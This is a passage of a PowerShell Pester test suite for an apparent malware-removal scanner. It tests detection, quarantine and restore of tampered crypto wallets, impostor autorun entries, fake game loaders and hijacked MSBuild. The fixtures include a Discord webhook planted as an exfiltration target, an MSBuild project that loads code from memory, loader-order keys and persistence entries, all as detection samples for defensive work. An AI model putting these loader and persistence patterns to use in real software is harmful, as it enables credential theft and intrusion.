            & $put 0x94 ([BitConverter]::GetBytes([uint16]0xF0))
            $table = 0x80 + 24 + 0xF0
            & $put $table ([Text.Encoding]::ASCII.GetBytes('.text'))
            & $put ($table + 40) ([Text.Encoding]::ASCII.GetBytes('.rsrc'))
            & $put ($table + 56) ([BitConverter]::GetBytes([uint32]4096))
            & $put ($table + 60) ([BitConverter]::GetBytes([uint32]4096))
            if ($Hash) { & $put 4200 ([Text.Encoding]::ASCII.GetBytes('[{"file":"resources\\app.asar","alg":"SHA256","value":"' + $Hash.ToLowerInvariant() + '"}]')) }
            [IO.File]::WriteAllBytes($Path, $bytes)
        }

        function New-Wallet {
            param([string]$Code = 'unlock(){ return seed }', [string]$Licence = $script:StockLicence, [string]$Kind = 'exodus')
            $local = Join-Path $TestDrive ('wallet-' + [guid]::NewGuid().ToString('N'))
            $folder = Join-Path $local 'exodus\app-26.1.5'
            $licenceName = 'LICENSE'
            if ($Kind -eq 'atomic') { $folder = Join-Path $local 'Programs\atomic'; $licenceName = 'LICENSE.electron.txt' }
            New-Item -ItemType Directory -Path (Join-Path $folder 'resources') -Force | Out-Null
            Set-Content -LiteralPath (Join-Path $folder $licenceName) -Value $Licence
            New-WalletArchive -Path (Join-Path $folder 'resources\app.asar') -Code $Code
            return [pscustomobject]@{ Local = $local; Folder = $folder; Archive = (Join-Path $folder 'resources\app.asar'); Licence = (Join-Path $folder $licenceName) }
        }
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Actions     = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
    }

    It 'leaves an unchanged wallet alone' {
        foreach ($kind in @('exodus', 'atomic')) { Test-WalletApps -LocalAppData (New-Wallet -Kind $kind).Local }
        Test-WalletApps -LocalAppData (Join-Path $TestDrive 'none')
        $script:Findings.Count | Should -Be 0
        Test-WalletChanged | Should -BeFalse
    }

    It 'finds the webhook a changed wallet reads from its licence file, removes both files and restores them' {
        $wallet = New-Wallet -Licence ($script:StockLicence + "`nhttps://discord.com/api/webhooks/1360401843963826236/SECRETKEY")
        $before = Get-FileSha256 $wallet.Archive
        Test-WalletApps -LocalAppData $wallet.Local
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'WALLET-ORDERS'
        $script:Findings[0].Tier | Should -Be 'Fix'
        ($script:Findings[0] | ConvertTo-Json -Depth 4) | Should -Not -Match 'SECRETKEY|1360401843963826236'

        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'quarantined'
        Test-Path -LiteralPath $wallet.Archive | Should -BeFalse
        Test-Path -LiteralPath $wallet.Licence | Should -BeFalse
        $script:Findings.Clear(); $script:Targets = @{}
        Test-WalletApps -LocalAppData $wallet.Local
        $script:Findings.Count | Should -Be 0

        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        Get-FileSha256 $wallet.Archive | Should -Be $before
        Test-Path -LiteralPath $wallet.Licence | Should -BeTrue
    }

    It 'finds a licence file that was replaced by a tracking number' {
        Test-WalletApps -LocalAppData (New-Wallet -Kind 'atomic' -Licence '5f0c7a5e-0b52-4c0e-9f0e-1d2a3b4c5d6e').Local
        $script:Findings[0].Rule | Should -Be 'WALLET-ORDERS'
        $script:Findings[0].Detail | Should -Match 'tracking number'
        Get-WalletLicenceVerdict -Text $script:StockLicence | Should -Be ''
        Get-WalletLicenceVerdict -Text '' | Should -Be ''
    }

    It 'finds injected code in the archive' {
        Test-WalletApps -LocalAppData (New-Wallet -Code 'embeds:[{title:"Exodus Injection",footer:"made by hackirby"}]').Local
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'WALLET-ARCHIVE'
        $script:Findings[0].Tier | Should -Be 'Fix'
        Test-WalletChanged | Should -BeTrue
    }

    It 'finds text that lies across two pieces of a large file' {
        $path = Join-Path $TestDrive 'large.bin'
        $bytes = New-Object byte[] (8MB + 4096)
        $word = [Text.Encoding]::ASCII.GetBytes('SquirrelInteractive.bin')
        [Array]::Copy($word, 0, $bytes, 8MB - 10, $word.Length)
        [IO.File]::WriteAllBytes($path, $bytes)
        Find-FileText -Path $path -Needles @('SquirrelInteractive.bin', 'hackirby') | Should -Be 'SquirrelInteractive.bin'
        @(Find-FileText -Path (Join-Path $TestDrive 'missing.bin') -Needles @('x')).Count | Should -Be 0
    }

    It 'compares the archive with the checksum inside the program' {
        $wallet = New-Wallet
        $real = Get-AsarHeaderHash $wallet.Archive
        $real | Should -Match '^[0-9A-F]{64}$'
        $program = Join-Path $wallet.Folder 'Exodus.exe'

        New-WalletProgram -Path $program
        Get-BuiltInAsarHash $program | Should -Be ''
        Test-WalletApps -LocalAppData $wallet.Local
        New-WalletProgram -Path $program -Hash $real
        Get-BuiltInAsarHash $program | Should -Be $real
        Test-WalletApps -LocalAppData $wallet.Local
        $script:Findings.Count | Should -Be 0

        New-WalletArchive -Path $wallet.Archive -Code 'unlock(){ return seed } /* repacked */'
        Test-WalletApps -LocalAppData $wallet.Local
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
    }

    It 'finds an extra start folder and a DLL with a system name' {
        $wallet = New-Wallet
        $start = Join-Path $wallet.Folder 'resources\app'
        New-Item -ItemType Directory -Path $start | Out-Null
        Set-Content -LiteralPath (Join-Path $start 'index.js') -Value 'require("../app.asar")'
        Set-Content -LiteralPath (Join-Path $wallet.Folder 'version.dll') -Value 'MZ'
        Set-Content -LiteralPath (Join-Path $wallet.Folder 'ffmpeg.dll') -Value 'MZ'
        Test-WalletApps -LocalAppData $wallet.Local
        @($script:Findings | ForEach-Object { $_.Rule }) | Should -Be @('WALLET-START', 'WALLET-DLL')
        @($script:Findings | ForEach-Object { $_.Tier }) | Should -Be @('Review', 'Fix')
    }

    It 'closes the wallet before its files are moved' {
        $targets = @([pscustomobject]@{ Action = 'Quarantine'; Target = 'C:\Users\a\AppData\Local\exodus\app-26.1.5\LICENSE' })
        Mock Get-Process { [pscustomobject]@{ Name = $Name } }
        Get-AffectedApps -Targets $targets | Should -Be 'Exodus'
    }

    It 'puts the wallet first in the recovery steps' {
        $titles = @(Get-RecoverySteps -Infected -WalletChanged | ForEach-Object { $_.Title })
        $titles[1] | Should -Match 'crypto wallet'
        @(Get-RecoverySteps -Infected | ForEach-Object { $_.Title }) -join '|' | Should -Not -Match 'right now'
        New-RecoveryHtml -Infected -WalletChanged | Should -Match 'official site'
    }
}

Describe 'Programs behind a trusted name' {

    BeforeAll {
        $script:TrustKey = 'HKCU:\Software\MBSR-Run-' + [guid]::NewGuid().ToString('N')
        # A Windows program with a few bytes added: it still says Microsoft,
        # but the signature no longer covers it.
        function New-UnsignedProgram {
            param([string]$Name)
            $folder = Join-Path $TestDrive ('AppData\Local\' + [guid]::NewGuid().ToString('N'))
            New-Item -ItemType Directory -Path $folder -Force | Out-Null
            $path = Join-Path $folder $Name
            [IO.File]::WriteAllBytes($path, ([IO.File]::ReadAllBytes((Join-Path $env:SystemRoot 'System32\where.exe')) + [byte[]](1, 2, 3)))
            return $path
        }
        function Set-RunValue {
            param([string]$Name, [string]$Value)
            if (-not (Test-Path -LiteralPath $script:TrustKey)) { New-Item -Path $script:TrustKey -Force | Out-Null }
            New-ItemProperty -LiteralPath $script:TrustKey -Name $Name -Value $Value -Force | Out-Null
        }
    }

    AfterAll { if (Test-Path -LiteralPath $script:TrustKey) { Remove-Item -LiteralPath $script:TrustKey -Recurse -Force } }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Actions     = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        if (Test-Path -LiteralPath $script:TrustKey) { Remove-Item -LiteralPath $script:TrustKey -Recurse -Force }
    }

    It 'removes the AmcaStealer autorun and its program, and can put them back' {
        $program = New-UnsignedProgram 'WindowsSystemService.exe'
        Set-RunValue 'WindowsSystemService' ('"' + $program + '" --silent')
        Test-RunKeys -Keys @($script:TrustKey)
        @($script:Findings | ForEach-Object { $_.Rule }) | Should -Be @('RUN-IMPOSTOR', 'IMPOSTOR-PROGRAM')
        @($script:Findings | ForEach-Object { $_.Tier }) | Should -Be @('Fix', 'Fix')
        foreach ($finding in $script:Findings.ToArray()) { @('removed', 'quarantined') | Should -Contain (Invoke-Finding $finding).Result }
        Test-Path -LiteralPath $program | Should -BeFalse
        (Get-Item -LiteralPath $script:TrustKey).GetValueNames() | Should -Not -Contain 'WindowsSystemService'
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        Test-Path -LiteralPath $program | Should -BeTrue
        (Get-Item -LiteralPath $script:TrustKey).GetValue('WindowsSystemService') | Should -Match '--silent'
    }

    It 'knows the autorun entries of Skuld and Powercat' {
        (Get-ImpostorVerdict -Name 'Realtek HD Audio Universal Service' -Command 'C:\Users\a\AppData\Roaming\Microsoft\Protect\SecurityHealthSystray.exe').High | Should -BeTrue
        (Get-ImpostorVerdict -Name 'Display Calibration' -Command '"C:\Users\a\AppData\Local\Java\jre\bin\javaw.exe" -jar "C:\Users\a\AppData\Local\Microsoft\GameDVR\mscorlib.dll"').High | Should -BeTrue
        (Get-ImpostorVerdict -Name 'Realtek HD Audio Universal Service' -Command '"C:\Program Files\Realtek\Audio\HDA\RtkAudUService64.exe" -background').High | Should -BeFalse
        (Get-ImpostorVerdict -Name 'SecurityHealth' -Command '%windir%\system32\SecurityHealthSystray.exe').High | Should -BeFalse
        (Get-ImpostorVerdict -Name 'Display Calibration' -Command 'C:\Windows\System32\dccw.exe').High | Should -BeFalse
    }

    It 'checks who signed a program that uses the name of a vendor' {
        $program = New-UnsignedProgram 'updater.exe'
        (Get-ImpostorVerdict -Name 'GoogleUpdateTaskMachineCore' -Command $program).High | Should -BeTrue
        (Get-ImpostorVerdict -Name 'Adobe Acrobat Update' -Command $program).Reason | Should -Match 'Adobe did not sign'
        Mock Get-SignerClaim { [pscustomobject]@{ Subject = 'CN=Google LLC, O=Google LLC, C=US'; SelfSigned = $false; Famous = 'Google LLC' } }
        Mock Test-IsSigned { $true }
        (Get-ImpostorVerdict -Name 'GoogleUpdateTaskMachineCore' -Command $program).Reason | Should -Be ''
    }

    It 'asks about an unsigned program that says it is from Microsoft' {
        Set-RunValue 'Helper' (New-UnsignedProgram 'helper.exe')
        Test-RunKeys -Keys @($script:TrustKey)
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
    }

    It 'ignores normal entries' {
        Set-RunValue 'OneDrive' '"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background'
        Set-RunValue 'Tool' '"C:\Program Files\Vendor\tool.exe"'
        Test-RunKeys -Keys @($script:TrustKey)
        $script:Findings.Count | Should -Be 0
    }

    It 'reads who a program says it is from' {
        $claim = Get-SignerClaim (Join-Path $env:SystemRoot 'explorer.exe')
        $claim.Famous | Should -Match '^Microsoft'
        $claim.SelfSigned | Should -BeFalse
        (Get-SignerClaim (New-UnsignedProgram 'plain.exe')).Subject | Should -Be ''
    }

    It 'stops a program with a forged Microsoft certificate' {
        Mock Get-SignerClaim { [pscustomobject]@{ Subject = 'CN=Microsoft Corporation, OU=Windows System Service'; SelfSigned = $true; Famous = 'Microsoft Corporation' } }
        $process = [pscustomobject]@{ ProcessName = 'WindowsSystemService'; Id = 999999; Path = 'C:\Users\a\AppData\Local\Temp\WinSysSvc\WindowsSystemService.exe' }
        $system = [pscustomobject]@{ ProcessName = 'tool'; Id = 999998; Path = 'C:\Program Files\Tool\tool.exe' }
        Test-MaliciousProcesses -Processes @($process, $system)
        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'IMPOSTOR-PROCESS'
        $script:Findings[0].Action | Should -Be 'StopProcess'
    }

    It 'removes a scheduled task that only borrows the name of a vendor' {
        $program = New-UnsignedProgram 'svc.exe'
        $task = [pscustomobject]@{ TaskName = 'GoogleUpdateTaskMachineCore'; TaskPath = '\'; Actions = @([pscustomobject]@{ Execute = $program; Arguments = '' }) }
        Test-ScheduledTasks -Tasks @($task)
        @($script:Findings | ForEach-Object { $_.Rule }) | Should -Be @('TASK-IMPOSTOR', 'IMPOSTOR-PROGRAM')
        $script:Findings[0].Action | Should -Be 'UnregisterTask'
    }

    It 'finds a WMI consumer that starts an unsigned program from the profile' {
        $bad = [pscustomobject]@{ Name = 'WinUpdateS-1-5'; CommandLineTemplate = (New-UnsignedProgram 'w.exe'); ExecutablePath = '' }
        $good = [pscustomobject]@{ Name = 'BVTConsumer'; CommandLineTemplate = 'C:\Program Files\Vendor\w.exe'; ExecutablePath = '' }
        Test-WmiPersistence -Consumers @($bad, $good)
        $mine = @($script:Findings | Where-Object { $_.Rule -eq 'WMI-CONSUMER' })
        $mine.Count | Should -Be 1
        $mine[0].Detail | Should -Match 'unsigned program'
    }
}

Describe 'Fake games' {

    BeforeAll {
        $script:GameKey = 'HKCU:\Software\MBSR-Game-' + [guid]::NewGuid().ToString('N')

        function New-GamePc {
            $base = Join-Path $TestDrive ('pc-' + [guid]::NewGuid().ToString('N'))
            $pc = @{ ProgramData = "$base\ProgramData"; AppData = "$base\Roaming"; LocalAppData = "$base\Local"; Public = "$base\Public"; Temp = "$base\Temp"; Downloads = @("$base\Downloads") }
            foreach ($key in @($pc.Keys)) { New-Item -ItemType Directory -Path @($pc[$key])[0] -Force | Out-Null }
            return $pc
        }
        function New-TestFile {
            param([string]$Path, [string]$Text = 'x')
            New-Item -ItemType Directory -Path (Split-Path -Parent $Path) -Force | Out-Null
            [IO.File]::WriteAllText($Path, $Text)
            return $Path
        }
        function New-GameZip {
            param([string]$Path, [string[]]$Names)
            Add-Type -AssemblyName System.IO.Compression
            $stream = [IO.File]::Create($Path)
            $zip = New-Object IO.Compression.ZipArchive($stream, [IO.Compression.ZipArchiveMode]::Create)
            foreach ($name in $Names) { $entry = $zip.CreateEntry($name).Open(); $entry.WriteByte(65); $entry.Dispose() }
            $zip.Dispose()
            $stream.Dispose()
        }
        function Get-Rules { @($script:Findings | ForEach-Object { $_.Rule } | Sort-Object) }
    }

    AfterAll { if (Test-Path -LiteralPath $script:GameKey) { Remove-Item -LiteralPath $script:GameKey -Recurse -Force } }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Actions     = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:Declined    = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:SilentScan  = $true
        $script:InfectionStart = $null
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        if (Test-Path -LiteralPath $script:GameKey) { Remove-Item -LiteralPath $script:GameKey -Recurse -Force }
    }

    It 'finds nothing on a normal PC' {
        $pc = New-GamePc
        # The same name in both places belongs to normal programs too.
        New-TestFile "$($pc.ProgramData)\obs-studio\plugin.dll" | Out-Null
        New-TestFile "$($pc.AppData)\obs-studio\global.ini" | Out-Null
        # The Node package "tmp" names its folders like the fake game does.
        New-TestFile "$($pc.Temp)\tmp-57257-9MAJQNI5VLPK\package.json" | Out-Null
        New-TestFile "$($pc.Temp)\build\App.csproj" '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup></Project>' | Out-Null
        New-TestFile "$($pc.AppData)\npm\tool.cmd" '@node "%~dp0\node_modules\tool\bin.js" %*' | Out-Null
        # Two words and a number outside a random folder.
        New-TestFile "$($pc.Temp)\python_setup_3812.exe" | Out-Null
        Test-GameLoader @pc
        Get-Rules | Should -BeNullOrEmpty
    }

    It 'leaves real Ren''Py games alone' {
        $pc = New-GamePc
        $top = $pc.Downloads[0]
        foreach ($name in 'MyNovel.exe', 'MyNovel.py', 'renpy\common\00start.rpy', 'game\archive.rpa', 'game\script.rpyc', 'lib\python3.9\site.pyc', 'data\save.key') {
            New-TestFile (Join-Path "$top\MyNovel-1.0-pc" $name) | Out-Null
        }
        New-GameZip "$top\MyNovel.zip" @('MyNovel/MyNovel.exe', 'MyNovel/renpy/__init__.py', 'MyNovel/game/archive.rpa', 'MyNovel/game/scripts.rpa')
        Test-GameLoader @pc
        Get-Rules | Should -BeNullOrEmpty
    }

    It 'takes the InProcSvr32 folder with everything in it and can put it back' {
        $pc = New-GamePc
        $folder = Join-Path $pc.ProgramData 'InProcSvr32'
        New-TestFile "$folder\CelSu16.exe" | Out-Null
        New-TestFile "$folder\TenioDL_core.dll" | Out-Null
        $before = Get-FolderHash $folder
        Test-GameLoader @pc
        Get-Rules | Should -Be @('GAME-KIT')
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Detail | Should -Match 'CelSu16\.exe'
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'quarantined'
        Test-Path -LiteralPath $folder | Should -BeFalse
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        Get-FolderHash $folder | Should -Be $before
    }

    It 'takes twin folders only when they came with the malware' {
        $pc = New-GamePc
        New-TestFile "$($pc.ProgramData)\InProcSvr32\a.exe" | Out-Null
        foreach ($name in 'shellhost', 'obs-studio') {
            New-TestFile "$($pc.ProgramData)\$name\a.dat" | Out-Null
            New-TestFile "$($pc.AppData)\$name\b.dat" | Out-Null
        }
        (Get-Item -LiteralPath "$($pc.ProgramData)\obs-studio").CreationTime = (Get-Date).AddDays(-90)
        Test-GameLoader @pc
        Get-Rules | Should -Be @('GAME-KIT', 'GAME-TWIN')
        $twin = @($script:Findings | Where-Object { $_.Rule -eq 'GAME-TWIN' })[0]
        $twin.Target | Should -Be "$($pc.ProgramData)\shellhost"
        $twin.Tier | Should -Be 'Fix'
        $twin.Data.Paths.Count | Should -Be 2
        [void](Invoke-Finding $twin)
        Test-Path -LiteralPath "$($pc.AppData)\shellhost" | Should -BeFalse
        Test-Path -LiteralPath "$($pc.AppData)\obs-studio" | Should -BeTrue
    }

    It 'knows the HijackLoader folder without the rest' {
        $pc = New-GamePc
        New-TestFile "$($pc.ProgramData)\broker_crypt_v4_i386\a.dat" | Out-Null
        New-TestFile "$($pc.AppData)\broker_crypt_v4_i386\b.dat" | Out-Null
        New-Item -ItemType Directory -Path "$($pc.Public)\.ff_tmp" | Out-Null
        Test-GameLoader @pc
        Get-Rules | Should -Be @('GAME-LEFTOVER', 'GAME-TWIN')
        @($script:Findings | ForEach-Object { $_.Tier } | Sort-Object) | Should -Be @('Fix', 'Review')
    }

    It 'finds the program that puts the malware back' {
        $pc = New-GamePc
        New-TestFile "$($pc.Temp)\goat_aisle_5521.exe" | Out-Null
        New-TestFile "$($pc.Temp)\zy47vvq40uk5e52i\spread_winter_4818.exe" | Out-Null
        Test-GameLoader @pc
        Get-Rules | Should -Be @('GAME-DROPPER', 'GAME-DROPPER')
        @($script:Findings | Where-Object { $_.Target -like '*goat_aisle*' })[0].Tier | Should -Be 'Fix'
        @($script:Findings | Where-Object { $_.Target -like '*spread_winter*' })[0].Tier | Should -Be 'Review'
    }

    It 'finds a build project that carries a program' {
        $pc = New-GamePc
        $folder = "$($pc.Temp)\tmp-57257-9MAJQNI5VLPK"
        New-TestFile "$folder\run.bat" "set MSBUILDENABLEALLPROPERTYFUNCTIONS=1`r`nconhost.exe --headless MSBuild.exe ""%~dp0Nancy.csproj"" /nologo /v:q" | Out-Null
        New-TestFile "$folder\Nancy.csproj" '<Project><Import Project="Nancy.Compile.targets"/></Project>' | Out-Null
        New-TestFile "$folder\Nancy.Compile.targets" ('<Project><PropertyGroup><A>' + ('4D5A9000' * 700) + '</A><B>$([System.AppDomain]::CurrentDomain.Load($(A)))</B></PropertyGroup></Project>') | Out-Null
        Test-GameLoader @pc
        Get-Rules | Should -Be @('GAME-PROJECT')
        $script:Findings[0].Target | Should -Be $folder
        $script:Findings[0].Tier | Should -Be 'Fix'
    }

    It 'reads split projects together and one sign alone is not enough' {
        Get-ProjectVerdict -Text 'set MSBUILDENABLEALLPROPERTYFUNCTIONS=1' | Should -BeNullOrEmpty
        Get-ProjectVerdict -Text ('<Data>' + ('A1' * 5000) + '</Data>') | Should -BeNullOrEmpty
        Get-ProjectVerdict -Text ('AppDomain]::CurrentDomain.Load ' + ('A1' * 5000)) | Should -Match 'from memory'
        Get-ProjectVerdict -Text '<UsingTask TaskName="A" TaskFactory="CodeTaskFactory" AssemblyFile="x"><Code>VirtualAlloc</Code></UsingTask>' | Should -Match 'hidden code'
        Get-ProjectVerdict -Text '<UsingTask TaskName="A" TaskFactory="CodeTaskFactory" AssemblyFile="x"><Code>Log.LogMessage</Code></UsingTask>' | Should -BeNullOrEmpty
    }

    It 'finds the fake game itself, in a folder and in a zip' {
        $pc = New-GamePc
        $top = $pc.Downloads[0]
        New-TestFile "$top\Cool Game\Setup.exe" | Out-Null
        New-TestFile "$top\Cool Game\data\python-packages\sys_config\core.pyc" | Out-Null
        New-TestFile "$top\Cool Game\data\libwin32.rpa" | Out-Null
        New-GameZip "$top\Crack.zip" @('Crack/Instaler.exe', 'Crack/data/archive.rpa', 'Crack/data/script.rpyc')
        New-GameZip "$top\Photos.zip" @('2025/a.jpg')
        Test-GameLoader @pc
        Get-Rules | Should -Be @('FAKE-GAME', 'FAKE-GAME')
        @($script:Findings | ForEach-Object { $_.Target } | Sort-Object) | Should -Be @("$top\Cool Game", "$top\Crack.zip")
        @($script:Findings | ForEach-Object { $_.Tier } | Select-Object -Unique) | Should -Be 'Fix'
    }

    It 'takes only the parts when the game was unpacked beside other files' {
        $pc = New-GamePc
        $desk = Join-Path (Split-Path -Parent $pc.Temp) 'Desktop'
        New-TestFile "$desk\Setup.exe" | Out-Null
        New-TestFile "$desk\data\libwin32.rpa" | Out-Null
        New-TestFile "$desk\homework.docx" | Out-Null
        Mock Get-ProtectedFolders { @($desk) }
        Test-FakeGames -Folders @($desk)
        Get-Rules | Should -Be @('FAKE-GAME')
        @($script:Findings[0].Data.Paths) | Should -Be @("$desk\data", "$desk\Setup.exe")
    }

    It 'reads the orders of the RenEngine loader' {
        $good = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('{"filename":"a.zip","password":"b","exec_file":"c.exe","sandbox":true}'))
        Test-IsLoaderKey (New-TestFile "$TestDrive\k1.key" $good) | Should -BeTrue
        Test-IsLoaderKey (New-TestFile "$TestDrive\k2.key" "-----BEGIN PRIVATE KEY-----`nMIIB") | Should -BeFalse
        Test-IsLoaderKey (New-TestFile "$TestDrive\k3.key" ([Convert]::ToBase64String([byte[]](1..90)))) | Should -BeFalse
    }

    It 'removes every start of the malware, also when its files are gone' {
        New-Item -Path $script:GameKey -Force | Out-Null
        New-ItemProperty -LiteralPath $script:GameKey -Name 'CircuitryAg' -Value '"C:\ProgramData\InProcSvr32\CircuitryAg.exe"' | Out-Null
        New-ItemProperty -LiteralPath $script:GameKey -Name 'Good' -Value '"C:\Program Files\Good\good.exe"' | Out-Null
        Test-RunKeys -Keys @($script:GameKey)
        Get-Rules | Should -Be @('RUN-VALUE')
        $script:Findings[0].Detail | Should -Match 'fake game'
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'
        (Get-Item -LiteralPath $script:GameKey).GetValueNames() | Should -Be 'Good'

        $script:Findings.Clear()
        $task = [pscustomobject]@{ TaskName = 'BackgroundTask'; TaskPath = '\'; Actions = @([pscustomobject]@{ Execute = 'C:\ProgramData\InProcSvr32\BlueSuite.exe'; Arguments = '' }) }
        $clean = [pscustomobject]@{ TaskName = 'Other'; TaskPath = '\'; Actions = @([pscustomobject]@{ Execute = 'C:\Program Files\Other\o.exe'; Arguments = '' }) }
        Test-ScheduledTasks -Tasks @($task, $clean)
        Get-Rules | Should -Be @('TASK-SUSPICIOUS')

        $script:Findings.Clear()
        Test-Services -Services @([pscustomobject]@{ Name = 'bad'; State = 'Running'; PathName = 'C:\ProgramData\InProcSvr32\a.exe' }, [pscustomobject]@{ Name = 'ok'; State = 'Running'; PathName = 'C:\Windows\system32\svchost.exe -k netsvcs' })
        Get-Rules | Should -Be @('SERVICE-USERPATH')
        $script:Findings[0].Tier | Should -Be 'Fix'
    }

    It 'is not confused by the real Windows registry key' {
        (Get-CommandRisk 'reg query HKCR\CLSID\{x}\InprocServer32').Score | Should -Be 0
        (Get-CommandRisk '"C:\Program Files\App\MSBuild.exe" C:\src\App.sln').Score | Should -Be 0
        (Get-CommandRisk 'MSBuild.exe "C:\Users\a\AppData\Local\Temp\x\Nancy.csproj" /nologo').Score | Should -BeGreaterThan 4
    }

    It 'takes all three startup files as one item, and the folder they start' {
        $pc = New-GamePc
        $startup = Join-Path (Split-Path -Parent $pc.Temp) 'Startup'
        foreach ($extension in 'lnk', 'bat', 'hta') { New-TestFile "$startup\Lamp.$extension" 'start "" "C:\ProgramData\NotThere\Lamp.exe"' | Out-Null }
        New-TestFile "$startup\mine.bat" 'echo hello' | Out-Null
        Test-StartupFolders -Folders @($startup)
        Get-Rules | Should -Be @('STARTUP-BATCH-REVIEW', 'STARTUP-TRIO')
        $trio = @($script:Findings | Where-Object { $_.Rule -eq 'STARTUP-TRIO' })[0]
        [void](Invoke-Finding $trio)
        @(Get-ChildItem -LiteralPath $startup | ForEach-Object { $_.Name }) | Should -Be 'mine.bat'
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        @(Get-ChildItem -LiteralPath $startup).Count | Should -Be 4
    }

    It 'recognises a startup batch file that starts the kit' {
        $file = New-TestFile "$TestDrive\one.bat" "@echo off`r`nstart """" ""C:\ProgramData\InProcSvr32\CelSu16.exe"""
        Get-ScriptFileVerdict -Path $file | Should -Match 'fake game'
    }

    It 'tells a hijacked MSBuild from a real one' {
        $tool = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe'
        (Get-BuildToolVerdict -Path $tool -CommandLine ('"' + $tool + '"')).Severity | Should -Be 'Medium'
        (Get-BuildToolVerdict -Path $tool -CommandLine ('"' + $tool + '"') -Remote '203.0.113.4:443').Severity | Should -Be 'High'
        (Get-BuildToolVerdict -Path $tool -CommandLine $tool -Infected $true).Severity | Should -Be 'High'
        (Get-BuildToolVerdict -Path $tool -CommandLine ($tool + ' "C:\Users\a\AppData\Local\Temp\q\Nancy.csproj" /nologo')).Severity | Should -Be 'Medium'
        (Get-BuildToolVerdict -Path $tool -CommandLine ($tool + ' /nologo /nr:false /v:minimal Build_3fa91c.csproj')).Severity | Should -Be 'Medium'
        (Get-BuildToolVerdict -Path $tool -CommandLine ($tool + ' C:\src\App.sln /m') -Infected $true).Severity | Should -BeNullOrEmpty
        (Get-BuildToolVerdict -Path 'C:\Program Files\Microsoft Visual Studio\2022\Community\MSBuild\Current\Bin\MSBuild.exe' -CommandLine 'MSBuild.exe' -Remote '203.0.113.4:443' -Infected $true).Severity | Should -BeNullOrEmpty
        (Get-BuildToolVerdict -Path $tool -CommandLine ($tool + ' /nologo /nodemode:1 /nodeReuse:true')).Severity | Should -BeNullOrEmpty
    }

    It 'stops the hijacked MSBuild and never moves the Windows program' {
        $tool = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe'
        Test-MaliciousProcesses -Processes @(
            [pscustomobject]@{ ProcessName = 'MSBuild'; Id = 991; Path = $tool; CommandLine = $tool; Remote = '203.0.113.4:443' },
            [pscustomobject]@{ ProcessName = 'CelSu16'; Id = 992; Path = 'C:\ProgramData\InProcSvr32\CelSu16.exe'; CommandLine = '' })
        Get-Rules | Should -Be @('GAME-MSBUILD', 'GAME-PROCESS')
        @($script:Findings | ForEach-Object { $_.Action } | Select-Object -Unique) | Should -Be 'StopProcess'
        Test-SafeToMove $tool | Should -BeFalse
    }

    It 'sees a borrowed program by the DLL beside it' {
        $folder = Join-Path $TestDrive ('b-' + [guid]::NewGuid().ToString('N'))
        $program = New-TestFile "$folder\Smart_Compiler.exe"
        New-TestFile "$folder\core.dll" | Out-Null
        Mock Get-ProgramPlace { 'Shared' }
        Mock Test-IsSigned { $true }
        Mock Test-IsInstalled { $false }
        Mock Get-SignatureState { 'Valid' }
        (Get-BorrowedVerdict $program).Reason | Should -BeNullOrEmpty
        Mock Get-SignatureState { 'NotSigned' }
        (Get-BorrowedVerdict $program).High | Should -BeFalse
        (Get-BorrowedVerdict $program).Reason | Should -Match 'nobody installed'
        Mock Get-SignatureState { 'HashMismatch' }
        (Get-BorrowedVerdict $program).High | Should -BeTrue
        # People patch programs of their own, and those live in their profile.
        Mock Get-ProgramPlace { 'User' }
        (Get-BorrowedVerdict $program).High | Should -BeFalse
        Mock Test-IsInstalled { $true }
        (Get-BorrowedVerdict $program).Reason | Should -BeNullOrEmpty
    }

    It 'looks only at programs in a folder of their own' {
        Get-ProgramPlace 'C:\ProgramData\DLL\Smart_Compiler.exe' | Should -Be 'Shared'
        Get-ProgramPlace 'C:\Users\a\AppData\Roaming\Spotify\Spotify.exe' | Should -Be 'User'
